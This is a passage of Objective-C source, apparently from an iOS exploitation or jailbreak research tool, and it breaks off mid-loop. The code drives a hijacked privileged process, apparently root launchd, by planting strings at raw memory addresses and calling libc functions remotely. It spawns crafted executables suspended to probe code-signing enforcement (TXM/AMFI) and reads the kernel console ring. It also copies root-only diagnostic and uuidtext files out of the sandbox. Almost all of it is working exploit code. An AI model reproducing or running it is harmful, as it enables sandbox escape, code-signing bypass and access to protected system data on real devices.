            KPXT4Out(report, @"MATRIX MODE: %@ (%lu runs) all on srcMacho START_SUSPENDED lt=0 (no static-TC mount bypass)", carrierInfo, (unsigned long)cRuns.count);

            gKPTMatrixStartDate = [NSDate dateWithTimeIntervalSinceNow:-2.0];
            NSString *stageExecLocal = [docsDir stringByAppendingPathComponent:@"txm72_stage_exec.bin"];
            NSString *stageProfLocal = [docsDir stringByAppendingPathComponent:@"txm72_stage_prof.bin"];
            NSString *stageInfoLocal = [docsDir stringByAppendingPathComponent:@"txm72_stage_info.plist"];
            BOOL infoStageOK = [infoData writeToFile:stageInfoLocal atomically:YES];
            KPXT4Out(report, @"staged Info.plist ok=%d len=%lu plannedRuns=%lu", infoStageOK, (unsigned long)infoData.length, (unsigned long)cRuns.count);
            uint64_t pathAddr = lbuf + 0x8000;
            uint64_t extraArgs[1] = { childArgAddr };

            NSUInteger cDone = 0, cSpawnOK = 0, cTrig = 0, cSkip = 0;
            BOOL ldBroken = NO;
            NSString *p17IdxPath = [docsDir stringByAppendingPathComponent:@"txm_v722_nextidx.txt"];
            NSString *p17IdxStr = [NSString stringWithContentsOfFile:p17IdxPath encoding:NSUTF8StringEncoding error:nil];
            long p17StartIdx = p17IdxStr ? [p17IdxStr integerValue] : 0;
            if (p17StartIdx < 0 || p17StartIdx >= (long)cRuns.count) p17StartIdx = 0;
            KPXT4Out(report, @"TXMD2-MODE v7.22 startIdx=%ld totalRuns=%lu prevBootChanged=%d prevStage=%@", p17StartIdx, (unsigned long)cRuns.count, bootChanged, prevStageStr.length ? prevStageStr : @"(none)");
            for (NSUInteger ri = 0; ri < cRuns.count; ri++) {
                @autoreleasepool {
                    if (ldBroken || !ls.havePending) {
                        ldBroken = YES;
                        break;
                    }
                    if (ri < (NSUInteger)p17StartIdx) continue;
                    NSData *p17NextD = [[NSString stringWithFormat:@"%lu\n", (unsigned long)(ri + 1)] dataUsingEncoding:NSUTF8StringEncoding];
                    KPXT4WriteSmallSync(p17IdxPath, p17NextD);
                    KPXT4FsyncDir(docsDir);
                    NSDictionary *it = cRuns[ri];
                    NSString *label = it[@"label"];
                    NSData *execData = it[@"execData"];
                    NSData *prov = it[@"prov"] ?: origCMS;
                    KPXT4SetDurableStage([NSString stringWithFormat:@"v70_fc_prep label=%@ idx=%lu/%lu kind=%@", label, (unsigned long)ri, (unsigned long)cRuns.count, it[@"kind"]]);

                    NSString *bDir = [workRoot stringByAppendingPathComponent:[NSString stringWithFormat:@"E%lu.app", (unsigned long)ri]];
                    KPXT_LdMkdirChmod(&ldCtx, bDir, 0755, ioRep);
                    NSString *execPath = [bDir stringByAppendingPathComponent:execName];
                    NSString *pPath = [bDir stringByAppendingPathComponent:@"embedded.mobileprovision"];
                    NSString *iPath = [bDir stringByAppendingPathComponent:@"Info.plist"];

                    KPXT4_LdUnlink(&ldCtx, execPath, ioRep);
                    KPXT4_LdUnlink(&ldCtx, pPath, ioRep);
                    KPXT4_LdUnlink(&ldCtx, iPath, ioRep);
                    BOOL weOK = [execData writeToFile:stageExecLocal atomically:YES];
                    BOOL wpOK = prov.length ? [prov writeToFile:stageProfLocal atomically:YES] : NO;

                    BOOL execOK = weOK && KPXT_LdCopyDataFile(&ldCtx, stageExecLocal, execPath, execData.length, ioRep);
                    BOOL provOK = wpOK && prov.length > 0 && KPXT_LdCopyDataFile(&ldCtx, stageProfLocal, pPath, prov.length, ioRep);
                    BOOL infoOK = infoStageOK && KPXT_LdCopyDataFile(&ldCtx, stageInfoLocal, iPath, infoData.length, ioRep);
                    if (execOK) KPXT4_LdChmod(&ldCtx, execPath, 0755, ioRep);
                    if (provOK) KPXT4_LdChmod(&ldCtx, pPath, 0644, ioRep);
                    if (infoOK) KPXT4_LdChmod(&ldCtx, iPath, 0644, ioRep);
                    KPXT6FlushBuf(ioRep);

                    if (!(execOK && provOK && infoOK)) {
                        cSkip++;
                        KPXT4Out(report, @"[%@] fresh-copy setup failed exec=%d prov=%d info=%d provLen=%lu we=%d wp=%d — skip",
                                 label, execOK, provOK, infoOK, (unsigned long)prov.length, weOK, wpOK);
                        if (ls.havePending) {
                            KPXT4_LdUnlink(&ldCtx, execPath, ioRep);
                            KPXT4_LdUnlink(&ldCtx, pPath, ioRep);
                            KPXT4_LdUnlink(&ldCtx, iPath, ioRep);
                            KPXT6FlushBuf(ioRep);
                        } else {
                            ldBroken = YES;
                            break;
                        }
                        continue;
                    }

                    __block KPXT6CRing rBefore = {0};
                    __block KPXT6CRing rAfter = {0};
                    __block BOOL haveBefore = NO;
                    __block BOOL haveAfter = NO;
                    KPXT4Out(report, @"[P17-PRE-SPAWN] idx=%lu label=%@ uuid=%@ provLen=%lu", (unsigned long)ri, label, it[@"p17uuid"] ?: @"-", (unsigned long)prov.length);
                    KPXT4SetDurableStage([NSString stringWithFormat:@"p17_spawn label=%@ uuid=%@", label, it[@"p17uuid"] ?: @"-"]);
                    BOOL planted = KPRPlantString(&ls, setjmpFn, pathAddr, execPath.UTF8String, srep, "txm70.exec_path");
                    KPXT6FlushBuf(srep);
                    KPRSpawnResult sr = (KPRSpawnResult){0};
                    sr.spawnRet = -999;
                    NSMutableString *wrep = [[NSMutableString alloc] init];
                    int ltRaw = [it[@"launchType"] intValue];
                    int ltUse = (ltRaw < 0) ? bestLT : ltRaw;
                    uint64_t hArgs[1] = { helperArgAddr };
                    const uint64_t *useArgs = [it[@"useHelper"] boolValue] ? hArgs : extraArgs;
                    CFAbsoluteTime tSpawn = CFAbsoluteTimeGetCurrent();
                    haveBefore = KPXT6CRingRead(&rBefore, slide);
                    if (planted) {
                        KPXT_RunSuspendedSpawnInLd(&ls, fnAdjust, lbuf, execPath, ltUse, &sr, wrep);
                    }
                    haveAfter = KPXT6CRingRead(&rAfter, slide);
                    (void)useArgs;
                    KPXT6FlushBuf(wrep);
                    cDone++;
                    int st = sr.waitStatus & 0xffff;
                    int termsig = st & 0x7f;
                    if (sr.spawnRet == 0) cSpawnOK++;
                    if ([it[@"trigger"] boolValue]) cTrig++;
                    NSString *co = sr.childOutput;
                    NSString *coShort = co.length ? [co substringToIndex:MIN(co.length, (NSUInteger)120)] : @"";
                    coShort = [coShort stringByReplacingOccurrencesOfString:@"\n" withString:@" | "];
                    BOOL lcOK = (sr.spawnRet == 0);
                    (void)bestLTFixed;
                    KPXT4Out(report, @"[%@] spawn: called=%d ret=%d(%s) pid=%d haveWait=%d st=0x%x termsig=%d pending=%d lt=%d ltUse=%d lcOK=%d t=%.3f childOut=%@",
                             label, sr.called, sr.spawnRet, sr.spawnRet > 0 ? strerror(sr.spawnRet) : "-", (int)sr.childPid, sr.haveWait,
                             (unsigned)st, termsig, ls.havePending, ltRaw, ltUse, lcOK ? 1 : 0, tSpawn, coShort);

                    KPXT4SetDurableStage([NSString stringWithFormat:@"v72_cring_after label=%@", label]);
                    lastAfterRing = rAfter;
                    haveLastAfterRing = haveAfter;
                    uint32_t dBytes = 0;
                    NSString *dTxt = KPXT6CRingDelta(&rBefore, &rAfter, &dBytes);
                    if (!haveBefore || !haveAfter || !dTxt) {
                        KPXT4Out(report, @"[%@ CRING] read failed haveBefore=%d haveAfter=%d deltaNil=%d", label, haveBefore, haveAfter, dTxt == nil);
                    } else if (!dTxt.length) {
                        KPXT4Out(report, @"[%@ CRING] (0 new bytes wOff=%u size=%u)", label, rBefore.wOff, rAfter.size);
                    } else {
                        NSUInteger filteredAne = 0;
                        NSString *cleanTxt = KPXT6KMsgFilterNoise(dTxt, &filteredAne);
                        NSString *amfiTxt = KPXT6ExtractAMFILines(dTxt, 60);
                        NSUInteger amfiN = amfiTxt.length ? (NSUInteger)[[amfiTxt componentsSeparatedByString:@"\n"] count] : 0;
                        if (amfiTxt.length) {
                            for (NSString *al in [amfiTxt componentsSeparatedByString:@"\n"]) {
                                if (allAmfiLines.count >= 500) break;
                                [allAmfiLines addObject:[NSString stringWithFormat:@"[%@] %@", label, al]];
                            }
                            KPXT4Out(report, @"[%@ AMFI] count=%lu:\n%@", label, (unsigned long)amfiN, amfiTxt);
                        }
                        NSString *cleanNoAmfi = cleanTxt;
                        if (amfiTxt.length && cleanTxt.length) {
                            NSMutableArray *nonA = [NSMutableArray array];
                            for (NSString *cl in [cleanTxt componentsSeparatedByString:@"\n"]) {
                                if (!KPXT6LineIsAMFI(cl)) [nonA addObject:cl];
                            }
                            cleanNoAmfi = [nonA componentsJoinedByString:@"\n"];
                        }
                        NSString *sampleS = cleanNoAmfi.length > 600 ? [cleanNoAmfi substringFromIndex:cleanNoAmfi.length - 600] : cleanNoAmfi;
                        sampleS = [sampleS stringByReplacingOccurrencesOfString:@"\n" withString:@" | "];
                        KPXT4Out(report, @"[%@ CRING] w0=%u w1=%u newBytes=%u filteredAne=%lu amfiLines=%lu cleanLen=%lu sample=%@",
                                 label, rBefore.wOff, rAfter.wOff, dBytes, (unsigned long)filteredAne, (unsigned long)amfiN,
                                 (unsigned long)cleanNoAmfi.length, sampleS.length ? sampleS : @"<none>");
                    }
                    KPXT4SetDurableStage([NSString stringWithFormat:@"v70_fc_done label=%@ ret=%d", label, sr.spawnRet]);

                    if (ls.havePending) {
                        KPXT4_LdUnlink(&ldCtx, execPath, ioRep);
                        KPXT4_LdUnlink(&ldCtx, pPath, ioRep);
                        KPXT4_LdUnlink(&ldCtx, iPath, ioRep);
                        KPXT6FlushBuf(ioRep);
                    }
                    if (!planted || !sr.called || !ls.havePending) {
                        ldBroken = YES;
                        KPXT4Out(report, @"[%@] session anomaly — stop loop for clean restore", label);
                    }
                }
            }

            gKPTMatrixEndDate = [NSDate dateWithTimeIntervalSinceNow:1.0];
            NSString *p17Verdict = (!ldBroken) ? @"V722_TXMD2_COMPLETED_NO_PANIC" : @"V722_TXMD2_STOPPED_OR_BROKEN";
            self.lastRunPassed = !ldBroken;
            KPXT4WriteSmallSync(p17IdxPath, [@"0\n" dataUsingEncoding:NSUTF8StringEncoding]);
            KPXT4FsyncDir(docsDir);
            KPXT4Out(report, @"TXMD2 Summary: runs=%lu done=%lu spawnOK=%lu trig=%lu skip=%lu broken=%d verdict=%@", (unsigned long)cRuns.count, (unsigned long)cDone, (unsigned long)cSpawnOK, (unsigned long)cTrig, (unsigned long)cSkip, ldBroken, p17Verdict);
            KPXT4Out(report, @"VERDICT: %@", p17Verdict);
            self.statusSummary = [NSString stringWithFormat:@"v7.22 done=%lu/%lu spawnOK=%lu trig=%lu broken=%d %@", (unsigned long)cDone, (unsigned long)cRuns.count, (unsigned long)cSpawnOK, (unsigned long)cTrig, ldBroken, p17Verdict];
            [KPLog.shared clearBreadcrumb];
            gKPTMatrixEndDate = [NSDate dateWithTimeIntervalSinceNow:1.0];
            KPXT4Out(report, @"TXMD2 matrix done (verdict=%@); proceeding to txm75.logarchive collection + OSLogStore AMFI reader (allow ~90s)", p17Verdict);
            KPXT4SetDurableStage([NSString stringWithFormat:@"v722_oslog_collection_start verdict=%@", p17Verdict]);

            // Root launchd runs Apple `/usr/bin/log show` directly (outside app sandbox; AMFI logs live in logd via os_log)
            KPXT4SetDurableStage(@"v720_archive_copy_begin");
            NSString *archiveRoot = [docsDir stringByAppendingPathComponent:@"txm75.logarchive"];
            NSFileManager *fm = NSFileManager.defaultManager;
            [fm removeItemAtPath:archiveRoot error:nil];
            for (NSString *fn in [fm contentsOfDirectoryAtPath:docsDir error:nil] ?: @[]) {
                if ([fn hasPrefix:@"txm74_diag_"] || [fn hasPrefix:@"txm75_diag_"]) [fm removeItemAtPath:[docsDir stringByAppendingPathComponent:fn] error:nil];
            }
            for (NSString *sub in @[@"", @"Persist", @"Special", @"timesync", @"Signpost", @"HighVolume", @"dsc"]) {
                NSString *dp = sub.length ? [archiveRoot stringByAppendingPathComponent:sub] : archiveRoot;
                [fm createDirectoryAtPath:dp withIntermediateDirectories:YES attributes:@{NSFilePosixPermissions: @(0755)} error:nil];
            }

            uint64_t usleepFn = KPXT_LdFn(&ldCtx, "usleep");
            if (usleepFn && ls.havePending) {
                uint64_t ua[1] = { 2000000 };
                uint64_t ur = 0;
                NSMutableString *ioU = [[NSMutableString alloc] init];
                KPRSessionCall(&ls, usleepFn, ua, 1, NULL, 0, 6000, &ur, ioU, "txm77.flush_sleep");
                KPXT6FlushBuf(ioU);
            }

            NSString *diagRoot = @"/var/db/diagnostics";
            NSString *dirDump3 = [docsDir stringByAppendingPathComponent:@"txm77_list_tmp.bin"];

            NSArray *subSpecs = @[
                @[@"Persist", @"6", @".tracev3"], @[@"Special", @"3", @".tracev3"],
                @[@"Signpost", @"2", @".tracev3"], @[@"timesync", @"5", @".timesync"]
            ];
            for (NSArray *spec in subSpecs) {
                if (!ls.havePending) break;
                NSString *sub = spec[0];
                NSUInteger maxTake = (NSUInteger)[spec[1] integerValue];
                NSString *suffix = spec[2];
                NSString *srcDir = [diagRoot stringByAppendingPathComponent:sub];
                NSString *dstDir = [archiveRoot stringByAppendingPathComponent:sub];
                NSMutableString *ioL = [[NSMutableString alloc] init];
                NSMutableDictionary<NSString *, NSNumber *> *tmap = nil;
                NSString *note = nil;
                NSArray *nms = KPXT_LdListDir(&ldCtx, srcDir, &tmap, &note, dirDump3, ioL);
                KPXT6FlushBuf(ioL);
                NSMutableArray *cands = [NSMutableArray array];
                for (NSString *nm in nms) {
                    if ([nm hasPrefix:@"."] || ![nm hasSuffix:suffix]) continue;
                    NSNumber *tp = tmap[nm];
                    if (tp && [tp unsignedIntValue] == 4) continue;
                    [cands addObject:nm];
                }
                [cands sortUsingComparator:^NSComparisonResult(NSString *a, NSString *b) { return [b compare:a]; }];
                KPXT4Out(report, @"arc list %@ count=%lu takePool=%lu {%@}", srcDir, (unsigned long)nms.count, (unsigned long)cands.count, note);
                NSUInteger taken = 0;
                for (NSString *nm in cands) {
                    if (taken >= maxTake || !ls.havePending) break;
                    NSString *srcPath = [srcDir stringByAppendingPathComponent:nm];
                    NSString *dstPath = [dstDir stringByAppendingPathComponent:nm];
                    NSMutableString *ioC = [[NSMutableString alloc] init];
                    size_t copied = 0;
                    int64_t fsize = 0;
                    BOOL cOK = KPXT_LdCopyHeadTail(&ldCtx, srcPath, dstPath, 32ULL * 1024ULL * 1024ULL, 1ULL, &copied, &fsize, ioC);
                    KPXT6FlushBuf(ioC);
                    KPXT4Out(report, @"arcCopy %@/%@ ok=%d fsize=%lld copied=%zu", sub, nm, cOK, fsize, copied);
                    if (cOK && copied > 0) taken++;
                }
            }

            // Probe linkat/link/clonefile/copyfile with exact errno, then copy/link all uuidtext with the best verified method.
            dlopen("/usr/lib/libcopyfile.dylib", RTLD_NOW);
            NSString *uuRoot = @"/var/db/uuidtext";
            NSMutableString *ioUR = [[NSMutableString alloc] init];
            NSMutableDictionary<NSString *, NSNumber *> *uuRTmap = nil;
            NSString *uuRNote = nil;
            NSArray *uuRootNms = KPXT_LdListDir(&ldCtx, uuRoot, &uuRTmap, &uuRNote, dirDump3, ioUR);
            KPXT6FlushBuf(ioUR);

            NSMutableArray<NSString *> *orderedUuDirs = [NSMutableArray array];
            for (NSString *nm in uuRootNms) {
                if (!nm.length || [nm hasPrefix:@"."]) continue;
                NSNumber *tp = uuRTmap[nm];
                BOOL isD = (tp && [tp unsignedIntValue] == 4);
                if (isD || nm.length == 2 || [nm isEqualToString:@"dsc"]) [orderedUuDirs addObject:nm];
            }
            [orderedUuDirs sortUsingSelector:@selector(compare:)];
            NSMutableArray<NSString *> *uuSeq = [NSMutableArray array];
            for (NSString *sub in @[@"dsc", @"dsc1"]) {
                if ([orderedUuDirs containsObject:sub] && ![uuSeq containsObject:sub]) [uuSeq addObject:sub];
            }
            for (NSString *sub in orderedUuDirs) {
                if (![uuSeq containsObject:sub]) [uuSeq addObject:sub];
            }

            uint64_t linkatFn = KPXT_LdFn(&ldCtx, "linkat");
            uint64_t linkFn = KPXT_LdFn(&ldCtx, "link");
            uint64_t cloneFn = KPXT_LdFn(&ldCtx, "clonefile");
            uint64_t copyFn = KPXT_LdFn(&ldCtx, "copyfile");
            uint64_t errFn = KPXT_LdFn(&ldCtx, "__error");
            uint64_t lseekFn = KPXT_LdFn(&ldCtx, "lseek");
            uint64_t getdFn = KPXT_LdFn(&ldCtx, "getdirentries");
            uint64_t lOpenFn = ldCtx.openFn, lCloseFn = ldCtx.closeFn, lWriteFn = ldCtx.writeFn;

            uint64_t cfCloneFlags = (1ULL << 24) | 8ULL | 2ULL;
            uint64_t cfDataFlags = 8ULL | 2ULL;

            uint64_t pathA = ldCtx.bufBase + 0x10000;
            uint64_t pathB = ldCtx.bufBase + 0x11000;
            uint64_t dataSlot = ldCtx.bufBase + 0x30000;
            uint64_t basepSlot = ldCtx.bufBase + 0x10800;

            NSString *uuDumpPath = [docsDir stringByAppendingPathComponent:@"txm79_uu_dirents.bin"];
            [[NSData data] writeToFile:uuDumpPath atomically:NO];
            chmod(uuDumpPath.fileSystemRepresentation, 0644);
            NSString *errPath = [docsDir stringByAppendingPathComponent:@"txm79_errno.bin"];
            [[NSData data] writeToFile:errPath atomically:NO];
            chmod(errPath.fileSystemRepresentation, 0644);

            int32_t dumpFd = -1, errFd = -1;
            if (KPRPlantStringQuiet(&ls, ldCtx.setjmpFn, pathB, uuDumpPath.UTF8String)) {
                uint64_t oa[3] = { pathB, (uint64_t)(O_WRONLY | O_CREAT | O_TRUNC), 0644 }, orv = 0;
                KPRSessionCallQuiet(&ls, lOpenFn, oa, 3, NULL, 0, &orv);
                dumpFd = KPRRetInt32(orv);
            }
            if (KPRPlantStringQuiet(&ls, ldCtx.setjmpFn, pathB, errPath.UTF8String)) {
                uint64_t oa[3] = { pathB, (uint64_t)(O_WRONLY | O_CREAT | O_TRUNC), 0644 }, orv = 0;
                KPRSessionCallQuiet(&ls, lOpenFn, oa, 3, NULL, 0, &orv);
                errFd = KPRRetInt32(orv);
            }
            int localDumpFd = open(uuDumpPath.fileSystemRepresentation, O_RDONLY);
            int localErrFd = open(errPath.fileSystemRepresentation, O_RDONLY);
            uint8_t *uuDirentBuf = (uint8_t *)malloc(0x10000);

            NSString *probeSrcDir = nil, *probeSrcName = nil, *probeDstSub = nil;
            for (NSString *sub in uuSeq) {
                if ([sub isEqualToString:@"dsc"]) continue;
                NSString *srcDir = [uuRoot stringByAppendingPathComponent:sub];
                NSMutableString *ioPL = [[NSMutableString alloc] init];
                NSMutableDictionary<NSString *, NSNumber *> *tm = nil;
                NSString *nt = nil;
                NSArray *fnames = KPXT_LdListDir(&ldCtx, srcDir, &tm, &nt, dirDump3, ioPL);
                for (NSString *fn in fnames) {
                    if ([fn hasPrefix:@"."]) continue;
                    NSNumber *tp = tm[fn];
                    if (tp && [tp unsignedIntValue] == 4) continue;
                    probeSrcDir = srcDir; probeSrcName = fn; probeDstSub = sub;
                    break;
                }
                if (probeSrcName) break;
            }

            NSUInteger uuMethod = 0;
            uint64_t uuMethodFlags = cfDataFlags;
            NSString *probeSrcFull = probeSrcDir ? [probeSrcDir stringByAppendingPathComponent:probeSrcName] : nil;
            NSString *probeDir = [docsDir stringByAppendingPathComponent:@"txm79_probe_out"];
            [fm createDirectoryAtPath:probeDir withIntermediateDirectories:YES attributes:@{NSFilePosixPermissions: @(0755)} error:nil];

            int64_t probeSrcSize = -1;
            if (probeSrcFull) {
                uint64_t qr = 0;
                if (KPRPlantStringQuiet(&ls, ldCtx.setjmpFn, pathA, probeSrcFull.UTF8String)) {
                    uint64_t oa[3] = { pathA, 0, 0 };
                    KPRSessionCallQuiet(&ls, lOpenFn, oa, 3, NULL, 0, &qr);
                    int32_t fsfd = KPRRetInt32(qr);
                    if (fsfd >= 0 && lseekFn) {
                        uint64_t sa[3] = { (uint64_t)(int64_t)fsfd, 0, 2 }, sr = 0;
                        if (KPRSessionCallQuiet(&ls, lseekFn, sa, 3, NULL, 0, &sr)) probeSrcSize = (int64_t)sr;
                        uint64_t ca[1] = { (uint64_t)(int64_t)fsfd }, cr = 0;
                        KPRSessionCallQuiet(&ls, lCloseFn, ca, 1, NULL, 0, &cr);
                    }
                }
            }

            struct { const char *tag; int kind; } probes[5] = {
                { "linkat", 0 },
                { "clonefile", 1 },
                { "copyfile_CLONE_DATA_STAT", 2 },
                { "copyfile_DATA_STAT", 3 },
                { "link", 4 },
            };
            for (int pi = 0; pi < 5; pi++) {
                int kind = probes[pi].kind;
                if (kind == 0 && !linkatFn) continue;
                if (kind == 4 && !linkFn) continue;
                if (kind == 1 && !cloneFn) continue;
                if ((kind == 2 || kind == 3) && !copyFn) continue;
                NSString *pdst = [probeDir stringByAppendingPathComponent:[NSString stringWithFormat:@"p_%d.bin", kind]];
                [fm removeItemAtPath:pdst error:nil];
                uint64_t retV = 0, qr = 0;
                BOOL callOK = NO;
                if (probeSrcFull && probeDstSub) {
                    if (kind == 0) {
                        NSString *pSubDir = [probeDir stringByAppendingPathComponent:probeDstSub];
                        [fm createDirectoryAtPath:pSubDir withIntermediateDirectories:YES attributes:@{NSFilePosixPermissions: @(0755)} error:nil];
                        int32_t sfd = -1, dfd = -1;
                        if (KPRPlantStringQuiet(&ls, ldCtx.setjmpFn, pathA, probeSrcDir.UTF8String)) {
                            uint64_t oa[3] = { pathA, 0, 0 };
                            KPRSessionCallQuiet(&ls, lOpenFn, oa, 3, NULL, 0, &qr);
                            sfd = KPRRetInt32(qr);
                        }
                        if (KPRPlantStringQuiet(&ls, ldCtx.setjmpFn, pathB, pSubDir.UTF8String)) {
                            uint64_t oa2[3] = { pathB, 0, 0 };
                            KPRSessionCallQuiet(&ls, lOpenFn, oa2, 3, NULL, 0, &qr);
                            dfd = KPRRetInt32(qr);
                        }
                        if (sfd >= 0 && dfd >= 0 && KPRPlantStringQuiet(&ls, ldCtx.setjmpFn, pathA + 0x400, probeSrcName.UTF8String)) {
                            uint64_t la[5] = { (uint64_t)(int64_t)sfd, pathA + 0x400, (uint64_t)(int64_t)dfd, pathA + 0x400, 0 };
                            callOK = KPRSessionCallQuiet(&ls, linkatFn, la, 5, NULL, 0, &retV);
                            pdst = [pSubDir stringByAppendingPathComponent:probeSrcName];
                        }
                        if (sfd >= 0) { uint64_t ca[1] = {(uint64_t)(int64_t)sfd}, cr = 0; KPRSessionCallQuiet(&ls, lCloseFn, ca, 1, NULL, 0, &cr); }
                        if (dfd >= 0) { uint64_t ca[1] = {(uint64_t)(int64_t)dfd}, cr = 0; KPRSessionCallQuiet(&ls, lCloseFn, ca, 1, NULL, 0, &cr); }
                    } else {
                        BOOL p1 = KPRPlantStringQuiet(&ls, ldCtx.setjmpFn, pathA, probeSrcFull.UTF8String);
                        BOOL p2 = KPRPlantStringQuiet(&ls, ldCtx.setjmpFn, pathB, pdst.UTF8String);
                        if (p1 && p2) {
                            if (kind == 4) {
                                uint64_t la[2] = { pathA, pathB };
                                callOK = KPRSessionCallQuiet(&ls, linkFn, la, 2, NULL, 0, &retV);
                            } else if (kind == 1) {
                                uint64_t la[3] = { pathA, pathB, 0 };
                                callOK = KPRSessionCallQuiet(&ls, cloneFn, la, 3, NULL, 0, &retV);
                            } else {
                                uint64_t fl = (kind == 2) ? cfCloneFlags : cfDataFlags;
                                uint64_t ca[4] = { pathA, pathB, 0, fl };
                                callOK = KPRSessionCallQuiet(&ls, copyFn, ca, 4, NULL, 0, &retV);
                            }
                        }
                    }
                }
                int ev = KPXT_LdReadErrno(&ldCtx, errFn, lseekFn, errFd, localErrFd);
                int32_t ri = KPRRetInt32(retV);
                BOOL dstEx = [fm fileExistsAtPath:pdst];
                unsigned long long dstSz = 0;
                if (dstEx) dstSz = [(NSNumber *)[[fm attributesOfItemAtPath:pdst error:nil] objectForKey:NSFileSize] unsignedLongLongValue];
                int afd = open(pdst.fileSystemRepresentation, O_RDONLY);
                BOOL appRead = afd >= 0;
                if (afd >= 0) close(afd);
                BOOL sizeMatch = (probeSrcSize >= 0 && (int64_t)dstSz == probeSrcSize && ri == 0 && callOK);
                KPXT4Out(report, @"uuProbe %s marker=%s callOK=%d ret=%d errno=%d dstEx=%d dstSz=%llu srcSz=%lld sizeMatch=%d appRead=%d",
                         probes[pi].tag, "txm79-uu-full", callOK, (int)ri, ev, dstEx, dstSz, probeSrcSize, sizeMatch, appRead);
                if (sizeMatch && kind != 0 && uuMethod == 0) {
                    uuMethod = (NSUInteger)kind;
                    uuMethodFlags = (kind == 2) ? cfCloneFlags : cfDataFlags;
                }
            }
            [fm removeItemAtPath:probeDir error:nil];
            KPXT4Out(report, @"uuProbe chosen method=%lu flags=%llu (1=clonefile 2=copyCLONE 3=copyDATA 4=link)", (unsigned long)uuMethod, (unsigned long long)uuMethodFlags);

            CFAbsoluteTime uuT0 = CFAbsoluteTimeGetCurrent();
            double uuCopyMaxSec = 85.0;
            NSUInteger uuDirsDone = 0, uuDirsFailed = 0, uuOK = 0, uuFail = 0, uuSkipDirEnt = 0, uuBadRec = 0, uuFallbackOK = 0, uuTimeUp = 0;
            size_t localDumpOff = 0;
            size_t useReclenOff = 4, useNameOff = 8;
            BOOL uuLayoutChecked = NO;
            NSMutableString *uuFailSamples = [NSMutableString string];
            NSMutableString *uuDscLog = [NSMutableString string];

            @try {
                for (NSString *sub in uuSeq) {
                    if (!ls.havePending || !uuDirentBuf || dumpFd < 0 || localDumpFd < 0 || uuMethod == 0) break;
                    if (CFAbsoluteTimeGetCurrent() - uuT0 > uuCopyMaxSec) { uuTimeUp = 1; break; }

                    NSString *srcDir = [uuRoot stringByAppendingPathComponent:sub];
                    NSString *dstD = [archiveRoot stringByAppendingPathComponent:sub];
                    [fm createDirectoryAtPath:dstD withIntermediateDirectories:YES attributes:@{NSFilePosixPermissions: @(0755)} error:nil];

                    int32_t sfd = -1, dfd = -1;
                    uint64_t qr = 0;
                    if (KPRPlantStringQuiet(&ls, ldCtx.setjmpFn, pathA, srcDir.UTF8String)) {
                        uint64_t oa[3] = { pathA, 0, 0 };
                        if (KPRSessionCallQuiet(&ls, lOpenFn, oa, 3, NULL, 0, &qr)) sfd = KPRRetInt32(qr);
                    }
                    if (uuMethod == 4) {
                        if (KPRPlantStringQuiet(&ls, ldCtx.setjmpFn, pathB, dstD.UTF8String)) {
                            uint64_t oa2[3] = { pathB, 0, 0 };
                            if (KPRSessionCallQuiet(&ls, lOpenFn, oa2, 3, NULL, 0, &qr)) dfd = KPRRetInt32(qr);
                        }
                    }
                    if (sfd < 0 || (uuMethod == 4 && dfd < 0) || !getdFn) {
                        uuDirsFailed++;
                        if (sfd >= 0) { uint64_t ca[1] = {(uint64_t)(int64_t)sfd}, cr = 0; KPRSessionCallQuiet(&ls, lCloseFn, ca, 1, NULL, 0, &cr); }
                        if (dfd >= 0) { uint64_t ca[1] = {(uint64_t)(int64_t)dfd}, cr = 0; KPRSessionCallQuiet(&ls, lCloseFn, ca, 1, NULL, 0, &cr); }
                        continue;
                    }

                    for (int ci = 0; ci < 64; ci++) {
                        if (!ls.havePending || uuTimeUp) break;
                        uint64_t ga[4] = { (uint64_t)(int64_t)sfd, dataSlot, 0x10000, basepSlot };
                        uint64_t gr = 0;
                        if (!KPRSessionCallQuiet(&ls, getdFn, ga, 4, NULL, 0, &gr)) break;
                        int32_t n = KPRRetInt32(gr);
                        if (n <= 0) break;

                        size_t wOff = 0;
                        BOOL wOK = YES;
                        while (wOff < (size_t)n) {
                            uint64_t wa[3] = { (uint64_t)(int64_t)dumpFd, dataSlot + wOff, (uint64_t)((size_t)n - wOff) };
                            uint64_t wr = 0;
                            if (!KPRSessionCallQuiet(&ls, lWriteFn, wa, 3, NULL, 0, &wr)) { wOK = NO; break; }
                            int32_t wn = KPRRetInt32(wr);
                            if (wn <= 0) { wOK = NO; break; }
                            wOff += (size_t)wn;
                        }
                        if (!wOK || localDumpFd < 0) break;

                        size_t got = 0;
                        while (got < (size_t)n) {
                            ssize_t rn = pread(localDumpFd, uuDirentBuf + got, (size_t)n - got, (off_t)(localDumpOff + got));
                            if (rn <= 0) break;
                            got += (size_t)rn;
                        }
                        localDumpOff += (size_t)n;
                        if (got != (size_t)n) { uuBadRec++; break; }

                        if (!uuLayoutChecked) {
                            uuLayoutChecked = YES;
                            if (got >= 24) {
                                uint16_t r0 = 0;
                                memcpy(&r0, uuDirentBuf + 4, 2);
                                if (uuDirentBuf[8] == '.' && uuDirentBuf[9] == 0 && r0 >= 12 && (r0 % 4) == 0 &&
                                    (size_t)r0 + 12 <= got && uuDirentBuf[r0 + 8] == '.' && uuDirentBuf[r0 + 9] == '.' && uuDirentBuf[r0 + 10] == 0) {
                                    useReclenOff = 4; useNameOff = 8;
                                }
                            }
                        }

                        size_t off = 0;
                        NSUInteger entriesSinceClock = 0;
                        while (off + useNameOff + 2 <= (size_t)n) {
                            const uint8_t *p = uuDirentBuf + off;
                            uint16_t reclen = 0;
                            memcpy(&reclen, p + useReclenOff, 2);
                            if (reclen < 12 || reclen < useNameOff + 2 || reclen > 1100 || (reclen % 4) != 0 || off + reclen > (size_t)n) {
                                uuBadRec++;
                                break;
                            }
                            size_t maxN = (size_t)(reclen - useNameOff);
                            size_t useN = 0;
                            while (useN < maxN && p[useNameOff + useN] != 0) useN++;
                            const char *cname = (const char *)(p + useNameOff);
                            uint8_t dtype = (useNameOff == 8) ? p[6] : p[useNameOff - 2];
                            if (useN > 0 && !(useN == 1 && cname[0] == '.') && !(useN == 2 && cname[0] == '.' && cname[1] == '.')) {
                                if (dtype == 4) {
                                    uuSkipDirEnt++;
                                } else if (cname[0] != '.') {
                                    NSString *fnS = [[NSString alloc] initWithBytes:cname length:useN encoding:NSUTF8StringEncoding] ?: @"?";
                                    NSString *sp = [srcDir stringByAppendingPathComponent:fnS];
                                    NSString *dp = [dstD stringByAppendingPathComponent:fnS];
                                    uint64_t retV = 0;
                                    BOOL cleanCall = NO;
